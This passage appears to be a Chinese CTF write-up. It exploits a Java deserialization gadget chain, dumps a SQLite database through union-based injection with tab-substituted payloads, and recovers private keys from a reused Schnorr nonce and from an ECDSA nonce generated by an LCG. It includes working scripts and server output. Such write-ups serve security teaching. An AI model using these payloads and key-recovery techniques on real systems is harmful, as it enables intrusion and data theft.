`Bins`​ 的 ​`readObject`​ 先读 ​`count`​、​`items`​ 和一个 tail 字节。当 ​`order.ready()`​、​`tail == (order.seal() & 0xff)`​、​`count == 2`​ 且 ​`items[0]`​ 是 ​`Plate`​、​`items[1]`​ 是 ​`Sheet`​ 时，调用 ​`order.compare(items[0], items[1])`。

```java
private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
    in.defaultReadObject();
    count = in.readInt();
    if (count < 0 || count > 2) {
        throw new IOException("range");
    }
    items = new Object[Math.max(count, 1)];
    for (int i = 0; i < count; i++) {
        items[i] = in.readObject();
    }
    int tail = in.readUnsignedByte();
    int expect = order == null ? -1 : (order.seal() & 0xff);
    if (order != null && order.ready() && tail == expect && count == 2
        && items[0] instanceof Plate && items[1] instanceof Sheet) {
        order.compare(items[0], items[1]);
    }
}
```

`Order.compare`​ 依次调用 ​`probe.touch(left)`​ 和 ​`probe.touch(right)`​。​`Probe.prepared()`​ 要求 ​`sink.carry()`​ 为真，并且 ​`mode()`​ 等于 ​`op`​；​`mode()`​ 解码出来是 ​`pair`。

`Probe.touch`​ 第一步调用目标的 ​`ink()`​，结果等于 ​`Label.cue()`​ 就把 ​`step`​ 置 1；第二步调用目标的 ​`folio()`​，结果非空就交给 ​`sink.keep()`​。方法名不是明文，​`spell`​ 用 ​`Ticks.wheel`​ 的表解出 ​`ink`​、​`folio`​、​`pair`。

`Plate.ink()`​ 返回构造时的字符串，所以 ​`Plate`​ 的 ink 要填 cue。​`Sheet.folio()`​ 只在 ​`name`​ 等于 ​`Label.held()`​ 时继续，名字不能含 ​`/`​、​`\`​、​`.`​，不能包含 ​`flag`​、​`proc`​、​`etc`​，目标必须在 ​`House.sheets()`​ 下，文件不超过 512 字节，然后 ​`Files.readString`。

`TideMark.keep`​ 要求 ​`roll == 0`​、​`witness == Label.witness(House.drift())`​，把值截到 512 个字符存进 ​`text`​；​`TideMark.readObject`​ 在 ​`carry == false`​ 时会把 ​`roll`​、​`witness`​、​`text`​ 清掉，所以序列化时 ​`carry` 必须是 true。

`Cast.line()`​ 拼 ​`place | watcher`​，当 ​`mark.text`​ 非空白且 ​`watcher`​ 等于 ​`Label.cue()`​ 时，再拼上 ​`mark.text().strip()`。

链条闭合：​`Bins`​ 触发 ​`Order.compare`​，​`Probe.touch`​ 先验 ​`Plate.ink`​ 再取 ​`Sheet.folio`​，把 ​`sheets/<Label.held()>`​ 的内容塞进同一个 ​`TideMark`​，最后 ​`Cast.line`​ 把它写进记录。先按这个链条读一次 ​`sheets/<Label.held()>`。

本地有 ​`javac`​ 和 ​`java`，版本是 OpenJDK 25.0.4.1。

```shell
$ which java javac; java -version 2>&1; javac -version 2>&1
/usr/bin/java
/usr/bin/javac
openjdk version "25.0.4.1" 2026-08-18
OpenJDK Runtime Environment (build 25.0.4.1+1-1-Debian)
OpenJDK 64-Bit Server VM (build 25.0.4.1+1-1-Debian, mixed mode, sharing)
javac 25.0.4.1
```

把题目源码原样编译。

```shell
$ cd /tmp && rm -rf zc_build zc_exp && mkdir -p zc_build zc_exp/ctf/tide && javac -encoding UTF-8 -d zc_build $(find zhechao_src/src -name '*.java') 2>&1 | tail -20; echo "javac exit=$?"; ls zc_build/ctf/tide | head
javac exit=0
Bins.class
Capsule$Guard.class
Capsule.class
Cast.class
Gauge.class
House.class
Label.class
LegacyLock.class
Order.class
Plate.class
```

写一个同包的 ​`ctf.tide.Forge`​，直接调用题目的 ​`House.fold`​、​`TideKey.night`​、​`TideKey.aad`​ 和 ​`Capsule.seal`​，不手抄算法。对象图按 ​`Bins`​ 的校验顺序搭：​`TideMark`​ 先 ​`plain()`​ 再 ​`align(witness)`​，​`Plate`​ 的 ink 用 cue，​`Sheet`​ 的 name 用 held，​`Probe`​ 的 op 用 ​`Probe.mode()`​，​`Bins`​ 放入两个元素后 ​`latch()`​，​`Cast`​ 的 watcher 用 cue，同时把 ​`mark`​ 和 ​`bins`​ 挂到 ​`Cast` 上。

```java
package ctf.tide;

import java.util.HexFormat;

public final class Forge {
    public static void main(String[] args) throws Exception {
        String plate = args.length > 0 ? args[0] : "HT-19C2";
        byte[] shown = HexFormat.of().parseHex(args.length > 1 ? args[1] : "9c21e74b");
        byte[] drift = House.fold(plate, shown);
        System.out.println("shown   = " + HexFormat.of().formatHex(shown));
        System.out.println("drift   = " + HexFormat.of().formatHex(drift));
        System.out.println("held    = " + Label.held(drift));
        System.out.println("cue     = " + Label.cue(drift));
        System.out.println("witness = " + String.format("%02x", Label.witness(drift) & 0xff));

        TideMark mark = new TideMark();
        mark.plain();
        mark.align(Label.witness(drift));
        Plate p = new Plate(Label.cue(drift));
        Sheet s = new Sheet(Label.held(drift));
        Probe probe = new Probe(Probe.mode(), mark);
        Order order = new Order(probe);
        Bins bins = new Bins(order);
        bins.add(p);
        bins.add(s);
        bins.latch();
        Cast cast = new Cast("东矶", Label.cue(drift), mark, bins);
        String token = Capsule.seal(TideKey.night(plate, drift), TideKey.aad(plate, TideKey.CAST, drift), cast);
        System.out.println("token   = " + token);
    }
}
```

编译运行，输出 drift、held、cue、witness 和 token。

```shell
$ cd /tmp && javac -encoding UTF-8 -cp zc_build -d zc_exp_out zc_exp/ctf/tide/Forge.java && java -cp zc_build:zc_exp_out ctf.tide.Forge HT-19C2 9c21e74b > zc_forge.txt 2>&1; echo exit=$?; cat zc_forge.txt
exit=0
shown   = 9c21e74b
drift   = 5331aaf1
held    = tysho
cue     = 37db
witness = 05
token   = ARcX9fVF9scmrsa+4/c/IFq2bfR6GBa8lMOfMP7SuC9dg5pK6Hbmcd+qp2Vrd/HhbYt/4x0JigXi5kVoZtGPaz2Ym5SXJ/bJGvyvgS7A2w1P4NkC8slxH/MC2c/zDmzXUDauikNE1V1plyzBO6cvzrm+MKUZBXdpRnYoH2rOA9CpLP1Q8rOkXepqoAXuBmYrF9UcnKQNMf8O2tKK/HhdJWuUoXYtvhRFZFW0LLNGqavcy5gAgb0P7QGyJs/gvtGp/GRNxW2PWvS0bRDnOk8J/WvUYm3zFnWVS87cWsFMIetvdisEZG1qD6fdBx/suxiu6JxAUvw3un3Mha1R1Y4L4QEr0GQnXcKTvCnfWt9cjeyupRuc2erd18SWUpfDwnWbOJ0tadrHBcRM0Ai3CWcaRwmQIcyiIpfvBq2HJPG7sstx+Y445cmY1QbFCslErmA=
```

drift 是 ​`5331aaf1`​，​`Sheet.folio()`​ 要读的 name 是 ​`tysho`​，​`Plate.ink`​ 要等于 ​`37db`​，​`TideMark.witness`​ 要等于 ​`05`。token 是夜班密钥封出来的合法胶囊。

把 token 放进 JSON，POST 到 ​`/cast`。请求是：

```http
POST /cast HTTP/1.1
Host: 111.74.9.131:59199
Content-Type: application/json
Accept: application/json
Content-Length: 462

{"capsule":"ARcX9fVF9scmrsa+4/c/IFq2bfR6GBa8lMOfMP7SuC9dg5pK6Hbmcd+qp2Vrd/HhbYt/4x0JigXi5kVoZtGPaz2Ym5SXJ/bJGvyvgS7A2w1P4NkC8slxH/MC2c/zDmzXUDauikNE1V1plyzBO6cvzrm+MKUZBXdpRnYoH2rOA9CpLP1Q8rOkXepqoAXuBmYrF9UcnKQNMf8O2tKK/HhdJWuUoXYtvhRFZFW0LLNGqavcy5gAgb0P7QGyJs/gvtGp/GRNxW2PWvS0bRDnOk8J/WvUYm3zFnWVS87cWsFMIetvdisEZG1qD6fdBx/suxiu6JxAUvw3un3Mha1R1Y4L4QEr0GQnXcKTvCnfWt9cjeyupRuc2erd18SWUpfDwnWbOJ0tadrHBcRM0Ai3CWcaRwmQIcyiIpfvBq2HJPG7sstx+Y445cmY1QbFCslErmA="}
```

服务端解析出 ​`Cast`​，​`Bins.readObject`​ 触发链条，​`Sheet.folio`​ 读 ​`sheets/tysho`​，​`Cast.line` 返回记录。

```shell
$ cd /tmp && tok=$(sed -n 's/^token   = //p' zc_forge.txt) && printf '{"capsule":"%s"}' "$tok" > zc_req.json && curl -s -i --max-time 20 -X POST http://111.74.9.131:59199/cast -H 'Content-Type: application/json' -H 'Accept: application/json' --data-binary @zc_req.json
HTTP/1.1 200 OK
Date: Sat, 31 Oct 2026 02:05:20 GMT
Content-type: application/json; charset=utf-8
Etag: "9c21e74b"
X-station: HT-19C2
Content-length: 75
X-content-type-options: nosniff
Cache-control: no-store

{"ok":true,"line":"东矶 | 37db | flag{4bOcxfkZjQZPjGYhLKPrJInphaSjWYKH}"}
```

记录行里出现了 flag，内容是 ​`sheets/tysho`​ 读出来的字符串。​`Cast.line`​ 只把 mark 文本拼进 ​`watcher` 匹配的那一行，说明前面的 cue、held、witness 和序列化顺序都对上了。

flag{4bOcxfkZjQZPjGYhLKPrJInphaSjWYKH}

### 旧新闻

访问 ​`http://111.74.9.131:38749/`​，回来一个只有“新闻详情查询”的页面，表单里只有一个 ​`id`​，默认值 1，下面挂着一条新闻，标题 ​`Welcome`​，正文是 The news system is still using a very old GET query.，脚注 ​`row id: 1`​。响应头里 ​`Server: Apache/2.4.69 (Debian)`​、​`X-Powered-By: PHP/8.2.35`。

```http
GET /?id=1 HTTP/1.1
Host: 111.74.9.131:38749
User-Agent: curl/8.22.0
Accept: */*
```

```text
HTTP/1.1 200 OK
Server: Apache/2.4.69 (Debian)
X-Powered-By: PHP/8.2.35
Content-Length: 2203

<article>
    <h2>Welcome</h2>
    <p>The news system is still using a very old GET query.</p>
    <small>row id: 1</small>
</article>
```

`id=2`​ 是另一篇 ​`Union`​，正文写着 ​`All article rows have three visible columns.`​，等于把列数报了出来。接着用 ​`01`​、​`1abc` 和单引号探它的类型和拼接方式。

```shell
$ curl -sS --max-time 15 "http://111.74.9.131:38749/?id=2" | sed -n '/<article>/,/<\/article>/p'
                    <h2>Union</h2>
                    <p>All article rows have three visible columns.</p>
                    <small>row id: 2</small>
$ curl -sS --max-time 15 "http://111.74.9.131:38749/?id=01" | sed -n '/<article>/,/<\/article>/p'
                    <h2>Welcome</h2>
                    <p>The news system is still using a very old GET query.</p>
                    <small>row id: 1</small>
$ curl -sS --max-time 15 "http://111.74.9.131:38749/?id=1abc" | grep '没有找到'
        	    <p>没有找到文章。</p>
$ curl -sS --max-time 15 "http://111.74.9.131:38749/?id=1%27" | grep -E 'input name|没有找到'
            <input name="id" value="1&#039;" autocomplete="off">
        	    <p>没有找到文章。</p>
```

`01`​ 命中 1、​`1abc` 不命中，是 SQLite 把文本按列亲和性转数字的行为。单引号没有把数据库报错带出来，错误被吞了，但值确实拼进了 SQL。

再试 ​`1+1`​，表单回填的值变成 ​`11`​，说明应用把空格删掉了。后面 payload 里的空格全部换成 ​`%09`。

```shell
$ curl -sS --max-time 15 "http://111.74.9.131:38749/?id=1+1" | grep 'input name'
            <input name="id" value="11" autocomplete="off">
```

用 Tab 顶替空格后 ​`union select`​ 通了。写了个小脚本，把 payload 原样拼进 ​`id`，再把回显里的标题、正文、row id 解析出来。

```python
import html
import re
import sys
import urllib.parse
import urllib.request

BASE = "http://111.74.9.131:38749/"

def query(payload):
    url = BASE + "?id=" + urllib.parse.quote(payload, safe=",()*=<>!-_.$/:")
    body = urllib.request.urlopen(url, timeout=20).read().decode("utf-8", "replace")
    rows = []
    for art in re.findall(r"<article>(.*?)</article>", body, re.S):
        h2 = re.search(r"<h2>(.*?)</h2>", art, re.S)
        p = re.search(r"<p>(.*?)</p>", art, re.S)
        rid = re.search(r"row id:\s*(.*?)</small>", art, re.S)
        rows.append(tuple(html.unescape(x.group(1)) if x else "" for x in (h2, p, rid)))
    return rows or ["没有找到文章"]

print(query(sys.argv[1]))
```

先拿三个字面量把列位标出来。

```shell
$ python3 sqlq.py "1	union	select	'AAA','BBB','CCC'"
[('Welcome', 'The news system is still using a very old GET query.', '1'), ('BBB', 'CCC', 'AAA')]
```

union 行的第一列落进 ​`row id`​，第二列进标题，第三列进正文，顺序是 ​`id,title,body`​。原来的文章和 union 行一起回来，说明 ​`id=1` 没让正常结果消失。

接着翻 ​`sqlite_master`。

```shell
$ python3 sqlq.py "1	union	select	1,group_concat(tbl_name),3	from	sqlite_master"
[('articles,flags', '3', '1'), ('Welcome', 'The news system is still using a very old GET query.', '1')]
$ python3 sqlq.py "1	union	select	1,group_concat(sql),3	from	sqlite_master"
[('CREATE TABLE articles (id INTEGER PRIMARY KEY, title TEXT NOT NULL, body TEXT NOT NULL),CREATE TABLE flags (id INTEGER PRIMARY KEY, flag TEXT NOT NULL)', '3', '1'), ('Welcome', 'The news system is still using a very old GET query.', '1')]
```

库里只有两张表，​`articles`​ 三列，​`flags`​ 只有 ​`id`​ 和 ​`flag`​。把 ​`articles` 整个拉出来看提示。

```shell
$ python3 sqlq.py "0	union	select	1,group_concat(id||'|'||title||'|'||body),3	from	articles"
[('1|Welcome|The news system is still using a very old GET query.,2|Union|All article rows have three visible columns.,3|Hint|Try making the normal result disappear first.', '3', '1')]
```

第三篇 ​`Hint`​ 写着 ​`Try making the normal result disappear first.`​，对应的就是 ​`id=0` 让原查询空集。

直接读 ​`flags`。

```http
GET /?id=0%09union%09select%091,group_concat(id||':'||flag),3%09from%09flags HTTP/1.1
Host: 111.74.9.131:38749
User-Agent: curl/8.22.0
Accept: */*
```

```shell
$ python3 sqlq.py "0	union	select	1,group_concat(id||':'||flag),3	from	flags"
[('1:flag{qt3r2Y5ntQ4vGp9t7PSDiRCk3sw35ff2}', '3', '1')]
```

再用 ​`hex()` 把字节原样拿一遍，排除页面渲染的干扰。

```shell
$ python3 sqlq.py "0	union	select	1,hex(flag),3	from	flags"
[('666C61677B717433723259356E7451347647703974375053446952436B33737733356666327D', '3', '1')]
```

`666C61677B`​ 是 ​`flag{`​，结尾 ​`7D`​ 是 ​`}`​，解出来和上面那行一致，​`flags` 全表只有这一行。

flag{qt3r2Y5ntQ4vGp9t7PSDiRCk3sw35ff2}

## Crypto

### reused chalk

`signatures.zip`​ 解压后只有一个 ​`signatures.json`，先把内容完整打印出来。

```shell
$ unzip -o signatures.zip
Archive:  signatures.zip
  inflating: signatures.json
$ cat signatures.json
{
  "scheme": "Schnorr-style demo",
  "equation": "s = k + H(r|message) * x mod q",
  "challenge": "H = SHA-256, decimal r, literal | separator, UTF-8 message",
  "p": "203956878356401977405765866929034577280193993314348263094772646453283062722701",
  "q": "101978439178200988702882933464517288640096996657174131547386323226641531361350",
  "g": "4",
  "public_key": "118214915323058461010232481653526089113905991793910164421703166570502701645844",
  "signatures": [
    {
      "message": "board notice: gate opens at 08:30",
      "r": "42509106072996501430058361777444621528267772083200234379747843947446340474222",
      "s": "99483388119457822550206655225867455309571972333674934874837352965586651616077"
    },
    {
      "message": "board notice: volunteers meet at 08:45",
      "r": "42509106072996501430058361777444621528267772083200234379747843947446340474222",
      "s": "89382129685141626866572530912553620381346245911285198969153582461382397819488"
    }
  ],
  "flag_cipher": "XOR with SHA-256(str(x)) repeated",
  "encrypted_flag_hex": "79556d551a187f70cadb183d797fc559affa75f27b9a22ab62a02df569349a826d507a53151c7f69cad716"
}
```

JSON 给了 ​`p`​、​`q`​、​`g`​、​`public_key`​ 和两条公告签名；两条的 ​`r`​ 都是 ​`42509106072996501430058361777444621528267772083200234379747843947446340474222`​，​`s`​ 分别是 ​`99483388119457822550206655225867455309571972333674934874837352965586651616077`​ 和 ​`89382129685141626866572530912553620381346245911285198969153582461382397819488`​。​`equation`​ 写的是 ​`s = k + H(r|message) * x mod q`​，​`challenge`​ 说明 ​`H`​ 是 SHA-256，输入为十进制 ​`r`​、字面量 ​`|` 和 UTF-8 消息。

两条签名共用同一个 ​`r`​。Schnorr 风格的承诺是 ​`r = g^k mod p`​，同一个 ​`r`​ 说明同一块白板上的两次签名用了同一个 ​`k`，也就是随机数池卡顿后重复发放了 nonce。

记两条消息的哈希为 $e_1$ 和 $e_2$，其中

$$
e_i = \operatorname{int}(\operatorname{SHA256}(r \parallel m_i),\,16)
$$

两个 ​`e`​ 都是 256 位且小于 ​`q`​，可以直接按整数参与模 ​`q` 运算。签名方程可以写成两行。

$$
s_1 \equiv k + e_1 x \pmod q
$$

$$
s_2 \equiv k + e_2 x \pmod q
$$

两式相减，​`k` 被消掉。

$$
s_1 - s_2 \equiv (e_1 - e_2)x \pmod q
$$

只要 ​`e_1 - e_2`​ 在模 ​`q` 下可逆，就能直接解出私钥。

$$
x \equiv (s_1 - s_2)(e_1 - e_2)^{-1} \pmod q
$$

把公式写进 ​`solve.py`​，同时用 ​`pow(g, x, p) == public_key`​ 和 ​`pow(g, k, p) == r` 两条断言检查恢复结果。

```python
import hashlib
import json

d = json.load(open("signatures.json", encoding="utf-8"))
p, q, g = int(d["p"]), int(d["q"]), int(d["g"])
y = int(d["public_key"])
s1, s2 = d["signatures"]

def challenge(sig):
    return int(hashlib.sha256(f"{sig['r']}|{sig['message']}".encode()).hexdigest(), 16)

e1, e2 = challenge(s1), challenge(s2)
x = (int(s1["s"]) - int(s2["s"])) * pow(e1 - e2, -1, q) % q
assert pow(g, x, p) == y

k = (int(s1["s"]) - e1 * x) % q
assert pow(g, k, p) == int(s1["r"])

ks = hashlib.sha256(str(x).encode()).digest()
ct = bytes.fromhex(d["encrypted_flag_hex"])
plain = bytes(c ^ ks[i % len(ks)] for i, c in enumerate(ct))
print("x =", x)
print("k =", k)
print("flag =", plain.decode())
```

跑脚本，看恢复出的 ​`x` 和 nonce 是否对得上。

```shell
$ python3 solve.py; echo "exit=$?"
x = 73498723498723498723498723498723498723498723498723498723498723498723498723
k = 44224422442244224422442244224422442244224422442244224422442244224422442244
flag = flag{a_reused_nonce_writes_the_private_key}
exit=0
```

输出的 ​`x`​ 和 ​`k`​ 都是循环的十进制串；脚本没有抛 ​`AssertionError`​，​`exit=0`​，说明公钥和承诺两处校验都通过，​`x`​ 是签名私钥，​`k` 是两条签名共用的 nonce。

最后处理 ​`flag_cipher`​：​`XOR with SHA-256(str(x)) repeated`​ 就是把 ​`SHA-256(str(x))`​ 的 32 字节 digest 循环异或。脚本用 ​`hashlib.sha256(str(x).encode()).digest()`​ 取原始摘要，按 ​`i % 32`​ 展开到密文长度，​`encrypted_flag_hex` 解出可读明文。

整个计算只用了 Python 标准库，SHA-256 的接口见 [hashlib — Secure hashes and message digests](https://docs.python.org/3/library/hashlib.html)。

flag{a_reused_nonce_writes_the_private_key}

### ECC_AGENT

连上 ​`111.74.9.131:43823`​，先回来一屏 ​`ECC_AGENT v1.0` 的横幅，下面列着可用的命令。

```shell
$ printf 'He1p\n' | timeout 15 nc 111.74.9.131 43823 | head -100
...
╔════════════════════════════════════╗
║         ECC_AGENT v1.0         ║
╚════════════════════════════════════╝

AI Reasoning System Online

Try:
- Generate next Thought
- Continue reasoning
- Think
- Show public information
- Show checkpoint signature
- Export encrypted memory
- Help

You > 
Assistant >
Interesting...
```

`He1p`​ 是拼错的 ​`Help`​，服务没有报错，只回了一句 ​`Interesting...`​。把四条命令一起发给 ​`probe.py`​，先把设计、公开参数、签名和密文都取回来。​`probe.py`​ 只是个按行发命令、按 ​`You >`​ 收输出的小封装，真正复现用后面的 ​`solve.py`。

```shell
$ python3 probe.py 'Help' 'Show public information' 'Show checkpoint signature' 'Export encrypted memory'
=== CMD: Help ===

Assistant >
Available Commands

Generate next Thought
Continue reasoning
Think
Show public information
Show checkpoint signature
Export encrypted memory
Help
Exit

Thought System:
x[i+1] = (a * x[i] + b) % n
Thought[i] = x[i]

The checkpoint signature uses Thought #100 as its ECDSA nonce.

ECDSA:
r = (kG).x mod n
s = k^(-1) * (z + r*d) mod n

Memory encryption:
R = yG
S = yQ
c = flag XOR KDF(S)

KDF:
x = S.x.to_bytes(32, "big")
block[i] = SHA256(b"ECC_AGENT-KDF" || i.to_bytes(4, "big") || x)
KDF(S) = block[0] || block[1] || ... (truncated to flag length)

You > 
=== CMD: Show public information ===

Assistant >
ECC Public Information

curve = NIST P-256
p = 115792089210356248762697446949407573530086143415290314195533631308867097853951
a = 115792089210356248762697446949407573530086143415290314195533631308867097853948
b = 41058363725152142129326129780047268409114441015993725554835256314039467401291
n = 115792089210356248762697446949407573529996955224135760342422259061068512044369
Gx = 48439561293906451759052585252797914202762949526041747995844080717082404635286
Gy = 36134250956749795798585127919587881956611106672985015071877198253568414405109
Qx = 74221643976710326643797745928242289277150286312447920885928104698049174654756
Qy = 102253028228322125844414438777490894776475526736907964461585909018865774522615
message = ECC_AGENT memory checkpoint v1
z = 74744602550933403797407833156054568275723577583448714737588344366594443780445
Thought Cache Size = 100

You > 
=== CMD: Show checkpoint signature ===

Assistant >
Signed Memory Checkpoint

r = 112950167495326970146212475959299614442796738295031835394127528683027792010402
s = 49205291970941957822758070869145312816493758658619318711188280298396098700028

You > 
=== CMD: Export encrypted memory ===

Assistant >
Encrypted Memory (elliptic-curve ElGamal)

Rx = 55668355433618596648008420080004769765630355014723589257987147302390097325275
Ry = 24533489475772961795840540281693680545905167801797305225953486132972271311999
c = 0xfceca46a0e79e4f478f81d4bc874763f01d220a854806490392339ea6c39410be5255044cf55

You > 
```

帮助里写得很直白：Thought 是模 ​`n`​ 的 LCG，​`Thought[i] = x[i]`​，而 checkpoint 签名的 ECDSA nonce 固定取 ​`Thought #100`​。只要能把历史 Thought 读出来，就能顺着递推算出第 100 项，nonce 不再是秘密。公开信息里 ​`z`​、​`Q=(Qx,Qy)`​、​`n`​ 和曲线参数都齐了，签名给了 ​`r,s`​，密文给了 ​`R=(Rx,Ry)`​ 和 ​`c`，缺的只有 nonce。

`Thought Cache Size = 100`​ 说明缓存里最多留 100 条，先看看每条 Thought 到底长什么样。新开一条连接，逐条发 ​`Generate next Thought`​，再发 ​`Think`​ 和 ​`Continue reasoning`。

```shell
$ python3 probe.py 'Generate next Thought' 'Generate next Thought' 'Think' 'Continue reasoning'
=== CMD: Generate next Thought ===

Assistant >
Thought #0

77599131935550057702469192483747119233968966693078874609994238315232877197428

You > 
=== CMD: Generate next Thought ===

Assistant >
Thought #1

58209114681495231045374719178614924529241780978321718493455782708752087267730

You > 
=== CMD: Think ===

Assistant >
Thought #2

25753798120699807787997407599730314715700322199392964334544731069292402949929

You > 
=== CMD: Continue reasoning ===

Assistant >
Thought #3

65664888402125858919961699308983584310434024235284014105401851186490902148229

You > 
```

几条命令对应同一个计数器，返回值按 ​`#0`​、​`#1`​、​`#2`​、​`#3`​ 递增，说明所谓 Thought Token 就是 LCG 的连续状态，没有哈希或截断。再发一次 ​`Show public information`​，​`Qx` 已经变成另一个值，说明每条连接都会重新生成密钥和 LCG 种子，Thought、签名和密文必须在同一条连接里收齐。

```shell
$ python3 probe.py 'Show public information'
=== CMD: Show public information ===

Assistant >
ECC Public Information
...
Qx = 58760355615560024851897758174310569489414130825985329260527110474503000714521
Qy = 7697362636718431145949785633119431916892361675753771727572448169596033742239
...
```

现在的已知量是连续状态 $x_0,x_1,x_2,\dots$，以及同一条连接上的 $Q,z,r,s,R,c$。LCG 的递推是

$$
x_{i+1} \equiv a x_i + b \pmod n
$$

相邻两式相减消去 $b$：

$$
x_2 - x_1 \equiv a (x_1 - x_0) \pmod n
$$

$x_1-x_0$ 与 $n$ 互素时直接求逆：

$$
a \equiv (x_2-x_1)(x_1-x_0)^{-1} \pmod n
$$

$$
b \equiv x_1 - a x_0 \pmod n
$$

把 $a,b$ 代回后面几个 Thought，全部相等，LCG 参数就确定了。第 100 个 nonce 是

$$
k \equiv x_{100} \equiv a^{100} x_0 + b \sum_{j=0}^{99} a^j \pmod n
$$

实际代码里直接循环 100 次，避免等比数列在 $a=1$ 时的除法问题。

ECDSA 的两个关系是

$$
r \equiv (kG)_x \pmod n
$$

$$
s \equiv k^{-1}(z + r d) \pmod n
$$

$k$ 已知后解出私钥：

$$
d \equiv (s k - z) r^{-1} \pmod n
$$

代回 $dG=Q$ 和 $(kG)_x \bmod n = r$ 两个等式校验，只有真正的那条 nonce 会同时满足。

ElGamal 的密文是 $R=yG$、$S=yQ$。因为 $Q=dG$，共享点不需要求 $y$：

$$
S = yQ = y(dG) = d(yG) = dR
$$

KDF 只使用 $S$ 的 x 坐标，按 4 字节大端计数器分块：

$$
\text{block}_i = \mathrm{SHA256}(\text{"ECC\_AGENT-KDF"} \parallel i_4 \parallel S_x)
$$

$$
m = c \oplus (\text{block}_0 \parallel \text{block}_1 \parallel \cdots)
$$

其中 $S_x$ 是 32 字节大端，$c$ 是服务端给的十六进制密文。到这里所有量都能从一次会话的输出里算出来。

把这些步骤写成一个脚本，连接后先取公开参数，再连发 6 次 ​`Generate next Thought`，用前三个状态解 LCG 并校验后三个，然后取签名、算 nonce、恢复私钥、取密文、算共享点、走 KDF 异或。

```python
import socket, re, hashlib, sys

HOST, PORT = '111.74.9.131', 43823
P = 0xffffffff00000001000000000000000000000000ffffffffffffffffffffffff
N = 0xffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551
A = P - 3
B = 0x5ac635d8aa3a93e7b3ebbd55769886bc651d06b0cc53b0f63bce3c3e27d2604b
G = (0x6b17d1f2e12c4247f8bce6e563a440f277037d812deb33a0f4a13945d898c296,
     0x4fe342e2fe1a7f9b8ee7eb4a7c0f9e162bce33576b315ececbb6406837bf51f5)

def inv(x, m=P):
    return pow(x % m, -1, m)

def padd(Q, R):
    if Q is None: return R
    if R is None: return Q
    x1,y1 = Q; x2,y2 = R
    if x1 == x2 and (y1 + y2) % P == 0: return None
    if Q == R:
        lam = (3*x1*x1 + A) * inv(2*y1) % P
    else:
        lam = (y2 - y1) * inv(x2 - x1) % P
    x3 = (lam*lam - x1 - x2) % P
    y3 = (lam*(x1 - x3) - y1) % P
    return (x3, y3)

def pmul(k, Q):
    k %= N
    R = None
    while k:
        if k & 1: R = padd(R, Q)
        Q = padd(Q, Q)
        k >>= 1
    return R

class Conn:
    def __init__(self):
        self.s = socket.create_connection((HOST, PORT), timeout=10)
        self.buf = b''
        self.read_until(b'You > ')
    def read_until(self, marker, timeout=10):
        self.s.settimeout(timeout)
        while marker not in self.buf:
            d = self.s.recv(8192)
            if not d: break
            self.buf += d
        i = self.buf.find(marker)
        if i >= 0:
            out, self.buf = self.buf[:i+len(marker)], self.buf[i+len(marker):]
        else:
            out, self.buf = self.buf, b''
        return out.decode(errors='replace')
    def cmd(self, c):
        self.s.sendall(c.encode() + b'\n')
        return self.read_until(b'You > ')
    def close(self):
        self.s.close()

def main():
    c = Conn()
    info = c.cmd('Show public information')
    print(info)
    pub = dict(re.findall(r'(\w+)\s*=\s*(-?\d+)', info))
    Q = (int(pub['Qx']), int(pub['Qy']))
    z = int(pub['z'])
    curve_n = int(pub['n'])
    assert curve_n == N, (curve_n, N)

    xs = []
    for i in range(6):
        out = c.cmd('Generate next Thought')
        m = re.search(r'Thought #(\d+)\s*\n+\s*(\d+)', out)
        print('thought parse:', m.groups() if m else out[:200])
        xs.append(int(m.group(2)))
    print('xs =', xs)
    a = (xs[2] - xs[1]) * inv(xs[1] - xs[0], N) % N
    b = (xs[1] - a*xs[0]) % N
    assert all((a*xs[i] + b) % N == xs[i+1] for i in range(len(xs)-1)), 'LCG mismatch'
    print('LCG a,b ok')

    sig = c.cmd('Show checkpoint signature')
    print(sig)
    sm = re.search(r'r\s*=\s*(\d+)\s*\n+\s*s\s*=\s*(\d+)', sig)
    r, s = int(sm.group(1)), int(sm.group(2))
    print('r,s =', r, s)

    found = None
    for idx in list(range(95, 106)):
        k = xs[0]
        for _ in range(idx):
            k = (a*k + b) % N
        Rk = pmul(k, G)
        if Rk and Rk[0] % N == r:
            d = (s*k - z) * inv(r, N) % N
            if pmul(d, G) == Q:
                found = (idx, k, d)
                print('FOUND nonce at thought #%d' % idx)
                break
    if not found:
        print('no nonce candidate matched; trying arbitrary k from sequence?')
        sys.exit(1)
    idx, k, d = found
    print('k =', k)
    print('d =', d)

    mem = c.cmd('Export encrypted memory')
    print(mem)
    mm = re.search(r'Rx\s*=\s*(\d+)\s*\n+\s*Ry\s*=\s*(\d+)\s*\n+\s*c\s*=\s*0x([0-9a-fA-F]+)', mem)
    Rx, Ry = int(mm.group(1)), int(mm.group(2))
    chex = mm.group(3)
    if len(chex) % 2: chex = '0' + chex
    ct = bytes.fromhex(chex)
    print('ct len', len(ct))

    S = pmul(d, (Rx, Ry))
    print('shared S =', S)
    xbytes = S[0].to_bytes(32, 'big')
    stream = b''
    i = 0
    while len(stream) < len(ct):
        stream += hashlib.sha256(b'ECC_AGENT-KDF' + i.to_bytes(4, 'big') + xbytes).digest()
        i += 1
    pt = bytes(x ^ y for x, y in zip(ct, stream))
    print('PLAINTEXT:', pt)
    try:
        print('FLAG:', pt.decode())
    except Exception:
        pass
    c.close()

main()
```

保存成 ​`solve.py` 后直接跑，关键回显如下。

```shell
$ python3 solve.py
...
Qx = 37774051261408111821073657476199673542169270172140043894266387276294260110360
Qy = 32042790390883296762216668851229863037961504077988737408728140302794541978913
...
thought parse: ('0', '103114319490086756340080126379889427936319642944965579706162351212832468624175')
thought parse: ('1', '70464157639627717323415206062763024639641626644669100506006775339087286357873')
thought parse: ('2', '98608197349903709098810528512173970733919977804433149120353007024396206182803')
...
LCG a,b ok
...
r = 112670161083470985862170304568266560409574233543949662252087797965218309431970
s = 107702512009161994107099401461318535450907515361285153263442881381632105936354
FOUND nonce at thought #100
k = 55050355881026203359317671888030863992173536083477588263168455369994096641381
d = 110428506148566823289032643325811897892930868153372277351369618098297599250743
...
ct len 38
shared S = (86669419613541777270803042579148996483424939632000513975739864397977052053182, 45828995204481086042018176136504109816527069061432847579170677200903755990777)
PLAINTEXT: b'flag{OrINWNHydkAZ0I0DQXPGs8HUdSes1x4J}'
FLAG: flag{OrINWNHydkAZ0I0DQXPGs8HUdSes1x4J}
```

